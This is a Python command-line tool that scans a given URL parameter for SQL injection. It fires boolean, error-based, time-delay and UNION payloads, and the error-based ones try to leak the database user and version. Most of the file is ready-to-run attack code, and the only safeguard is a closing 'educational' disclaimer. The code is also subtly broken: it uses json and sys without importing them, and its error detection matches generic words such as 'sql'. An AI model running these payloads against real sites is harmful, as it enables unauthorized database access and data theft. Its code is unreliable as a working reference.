import requests
import argparse
import time
import logging
import re

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(levelname)s: %(message)s')

class SQLInjectionScanner:
    def __init__(self, url, vulnerable_param="id", method="GET", headers=None):
        self.url = url
        self.vulnerable_param = vulnerable_param
        self.method = method.upper()
        self.headers = headers if headers else {}
        self.session = requests.Session()
        self.base_payload = f"' OR 1=1 -- "
        self.false_payload = f"' OR 1=2 -- "
        self.true_response_length = None
        self.false_response_length = None

    def _make_request(self, payload, delay=0):
        try:
            injected_url = self.url
            data = {}
            params = {}

            if '=' in self.vulnerable_param:
                param_name, _ = self.vulnerable_param.split('=', 1)
            else:
                param_name = self.vulnerable_param

            if self.method == "GET":
                params = {param_name: payload}
            elif self.method == "POST":
                data = {param_name: payload}
            else:
                logging.error(f"[!] Unsupported HTTP method: {self.method}")
                return None, 0

            start_time = time.time()
            if self.method == "GET":
                response = self.session.get(injected_url, params=params, headers=self.headers, timeout=15)
            elif self.method == "POST":
                response = self.session.post(injected_url, data=data, headers=self.headers, timeout=15)
            end_time = time.time()

            return response.text, (end_time - start_time)
        except requests.exceptions.RequestException as e:
            logging.error(f"[!] Request error: {e}")
            return None, 0

    def _test_boolean_based(self):
        logging.info("[+] Testing for Boolean-based SQL Injection...")
        true_response, _ = self._make_request(self.base_payload)
        false_response, _ = self._make_request(self.false_payload)

        if true_response and false_response:
            self.true_response_length = len(true_response)
            self.false_response_length = len(false_response)
            
            if self.true_response_length != self.false_response_length:
                logging.info("[+] Boolean-based SQL Injection vulnerability detected!")
                return True
            else:
                logging.info("[-] No Boolean-based SQL Injection vulnerability detected.")
        return False

    def _test_error_based(self):
        logging.info("[+] Testing for Error-based SQL Injection...")
        error_payloads = [
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x717a787871,(SELECT USER()),0x7178787a71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) -- ",
            "' AND 1=CAST((SELECT @@version) AS INT) -- ",
            "' AND (SELECT 0x50524F42494E47 FROM DUAL WHERE 1=1 AND 1=CAST(SUBSTRING(VERSION(),1,1) AS INT)) -- "
        ]
        for payload in error_payloads:
            response_text, _ = self._make_request(payload)
            if response_text and ("syntax error" in response_text.lower() or "mysql" in response_text.lower() or "sql" in response_text.lower() or "warning" in response_text.lower()):
                logging.info(f"[+] Error-based SQL Injection vulnerability detected with payload: {payload}")
                return True
        logging.info("[-] No Error-based SQL Injection vulnerability detected.")
        return False

    def _test_time_based(self, delay_time=5):
        logging.info(f"[+] Testing for Time-based SQL Injection (delay={delay_time}s)...")
        time_payloads = [
            f"' AND SLEEP({delay_time}) -- ", # MySQL/PostgreSQL
            f"' WAITFOR DELAY '00:00:{delay_time}' -- ", # MSSQL
            f"' OR 1=1 AND PG_SLEEP({delay_time}) -- " # PostgreSQL
        ]
        
        # Test a normal request to get a baseline response time
        _, baseline_time = self._make_request("1") # Assuming '1' is a valid, fast parameter value
        logging.info(f"[*] Baseline response time: {baseline_time:.2f} seconds")

        for payload in time_payloads:
            logging.info(f"[*] Trying payload: {payload.strip()}")
            _, response_time = self._make_request(payload)
            logging.info(f"[*] Response time with payload: {response_time:.2f} seconds")
            if response_time >= baseline_time + delay_time - 1: # Allow for some network latency
                logging.info(f"[+] Time-based SQL Injection vulnerability detected with payload: {payload}")
                return True
        logging.info("[-] No Time-based SQL Injection vulnerability detected.")
        return False

    def _test_union_based(self):
        logging.info("[+] Testing for Union-based SQL Injection...")
        # Determine number of columns
        order_by_payload = "' ORDER BY {} -- "
        num_columns = 0
        for i in range(1, 20): # Try up to 20 columns
            payload = order_by_payload.format(i)
            response_text, _ = self._make_request(payload)
            if response_text and "unknown column" not in response_text.lower() and "order by clause" not in response_text.lower():
                num_columns = i
            else:
                break
        
        if num_columns == 0:
            logging.info("[-] Could not determine number of columns for Union-based SQL Injection.")
            return False
        
        logging.info(f"[*] Determined {num_columns} columns.")
        
        # Try to inject UNION SELECT
        union_payload = "' UNION SELECT " + ",".join([f"{i}" for i in range(1, num_columns + 1)]) + " -- "
        logging.info(f"[*] Trying UNION payload: {union_payload.strip()}")
        response_text, _ = self._make_request(union_payload)
        
        if response_text and any(str(i) in response_text for i in range(1, num_columns + 1)):
            logging.info(f"[+] Union-based SQL Injection vulnerability detected!")
            return True
        
        logging.info("[-] No Union-based SQL Injection vulnerability detected.")
        return False

    def scan(self):
        logging.info(f"[*] Starting SQL Injection scan on {self.url} with parameter {self.vulnerable_param} using {self.method} method")
        if self.headers:
            logging.info(f"[*] With custom headers: {self.headers}")

        vulnerable = False
        
        if self._test_boolean_based():
            vulnerable = True
        
        if self._test_error_based():
            vulnerable = True
            
        if self._test_time_based():
            vulnerable = True
            
        if self._test_union_based():
            vulnerable = True

        if vulnerable:
            logging.info("\n[!!!] Potential SQL Injection vulnerabilities found!")
        else:
            logging.info("\n[---] No obvious SQL Injection vulnerabilities found.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SQL Injection Scanner Tool.")
    parser.add_argument("--url", required=True, help="Target URL (e.g., http://example.com/products).")
    parser.add_argument("--param", default="id", help="Vulnerable parameter (e.g., 'id' or 'search=query').")
    parser.add_argument("--method", default="GET", choices=["GET", "POST"], help="HTTP method to use (GET or POST).")
    parser.add_argument("--headers", help="Custom HTTP headers as a JSON string (e.g., '{\"User-Agent\": \"MyAgent\"}').")

    args = parser.parse_args()

    custom_headers = None
    if args.headers:
        try:
            custom_headers = json.loads(args.headers)
        except json.JSONDecodeError:
            logging.error("Invalid JSON format for headers. Please use a valid JSON string.")
            sys.exit(1)

    scanner = SQLInjectionScanner(args.url, args.param, args.method, custom_headers)
    scanner.scan()

    logging.info("\n[LEGAL DISCLAIMER] This tool is for educational and simulated purposes only. Unauthorized SQL injection is illegal and unethical.")